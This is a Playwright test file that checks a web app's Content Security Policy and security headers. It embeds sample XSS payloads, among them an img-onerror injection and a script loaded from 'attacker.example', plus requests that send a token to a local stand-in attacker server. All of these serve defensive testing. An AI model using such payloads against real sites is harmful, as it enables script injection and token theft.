import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'

import { expect, test, type Page } from '@playwright/test'

import { runCard, startExperiment, uniquePrompt } from './helpers.ts'

/** Collects everything the browser blocks from the first byte of the page on. */
async function recordViolations(page: Page): Promise<() => Promise<string[]>> {
  await page.addInitScript(() => {
    const blocked: string[] = []
    Object.assign(window, { cspBlocked: blocked })
    document.addEventListener('securitypolicyviolation', (e) => {
      blocked.push(`${e.effectiveDirective} ${e.blockedURI}`)
    })
  })
  return () => page.evaluate(() => (window as unknown as { cspBlocked: string[] }).cspBlocked)
}

test.describe('Milestone 4: browser security rules', () => {
  test('the app works fully under the policy', async ({ page }) => {
    const violations = await recordViolations(page)
    await startExperiment(page, uniquePrompt('Policy check'), ['Mock Fast'])
    await expect(runCard(page, 'Mock Fast').getByText('Completed')).toBeVisible()
    await page.getByRole('button', { name: 'Provider keys' }).click()
    await expect(page.getByRole('heading', { name: 'Provider keys', exact: true })).toBeVisible()
    expect(await violations()).toEqual([])
  })

  test('injected script does not run', async ({ page }) => {
    const violations = await recordViolations(page)
    await page.goto('/')
    const ran = await page.evaluate(async () => {
      const w = window as unknown as Record<string, unknown>
      const attempts: Record<string, () => void> = {
        // The classic XSS payload.
        innerHTML: () => {
          document.body.insertAdjacentHTML('beforeend', '<img src=x onerror="window.xssRan=1">')
        },
        inlineScript: () => {
          const s = document.createElement('script')
          s.textContent = 'window.xssRan=1'
          document.body.append(s)
        },
        foreignScript: () => {
          const s = document.createElement('script')
          s.src = 'https://attacker.example/x.js'
          document.body.append(s)
        },
        evaluate: () => {
          new Function('window.xssRan=1')()
        },
      }
      const refused: string[] = []
      // From a timer: Playwright exempts code running directly inside
      // evaluate() from the eval rule, which a real attack wouldn't be.
      await new Promise<void>((resolve) =>
        setTimeout(() => {
          for (const [name, attempt] of Object.entries(attempts)) {
            try {
              attempt()
            } catch {
              refused.push(name)
            }
          }
          setTimeout(resolve, 300)
        }, 0),
      )
      return { executed: w.xssRan ?? null, refused }
    })
    expect(ran.executed).toBeNull()
    expect(ran.refused).toEqual(['innerHTML', 'inlineScript', 'foreignScript', 'evaluate'])
    expect((await violations()).length).toBeGreaterThanOrEqual(4)
  })

  test('script already present in the HTML does not run either', async ({ page }) => {
    // Trusted Types only watches running code; this is script-src's job alone.
    const violations = await recordViolations(page)
    await page.route('**/', async (route) => {
      const response = await route.fetch()
      const body = (await response.text()).replace(
        '</body>',
        '<script>window.xssRan = 1</script><img src="/x" onerror="window.xssRan = 1"></body>',
      )
      expect(body).toContain('xssRan')
      await route.fulfill({ response, body })
    })
    await page.goto('/')
    await expect
      .poll(async () => (await violations()).filter((v) => v.startsWith('script-src')).length)
      .toBeGreaterThanOrEqual(2) // the script and the onerror; each policy copy reports
    expect(await page.evaluate(() => 'xssRan' in window)).toBe(false)
  })

  test('script on the page cannot send data to another site', async ({ page }) => {
    const violations = await recordViolations(page)
    // A real second site that accepts anything, so only the policy can stop it.
    const received: string[] = []
    const attacker = createServer((req, res) => {
      received.push(req.url ?? '')
      res.setHeader('Access-Control-Allow-Origin', '*')
      res.end()
    })
    await new Promise<void>((resolve) => attacker.listen(0, '127.0.0.1', resolve))
    const target = `http://127.0.0.1:${(attacker.address() as AddressInfo).port}`
    try {
      expect((await fetch(`${target}/reachable`)).ok).toBe(true)
      await page.goto('/')
      const outcome = await page.evaluate(async (url) => {
        new Image().src = `${url}/pixel?token=secret`
        const result = await fetch(`${url}/steal?token=secret`).then(
          () => 'sent',
          () => 'blocked',
        )
        await new Promise((resolve) => setTimeout(resolve, 300))
        return result
      }, target)
      expect(outcome).toBe('blocked')
      expect(received).toEqual(['/reachable'])
      expect((await violations()).map((v) => v.split(' ')[0])).toEqual(
        expect.arrayContaining(['connect-src', 'img-src']),
      )
    } finally {
      attacker.close()
    }
  })

  test('the policy is in the page itself, and headers forbid framing', async ({ request }) => {
    const response = await request.get('/')
    const html = await response.text()
    const meta = html.indexOf('http-equiv="Content-Security-Policy"')
    expect(meta).toBeGreaterThan(0)
    expect(meta).toBeLessThan(html.indexOf('<script'))
    const headers = response.headers()
    expect(headers['content-security-policy']).toContain("frame-ancestors 'none'")
    expect(headers['x-content-type-options']).toBe('nosniff')
    expect(headers['referrer-policy']).toBe('no-referrer')
    const api = await request.get('/api/v1/experiments')
    expect(api.headers()['cache-control']).toBe('no-store')
    expect(api.headers()['content-security-policy']).toContain("default-src 'none'")
  })
})
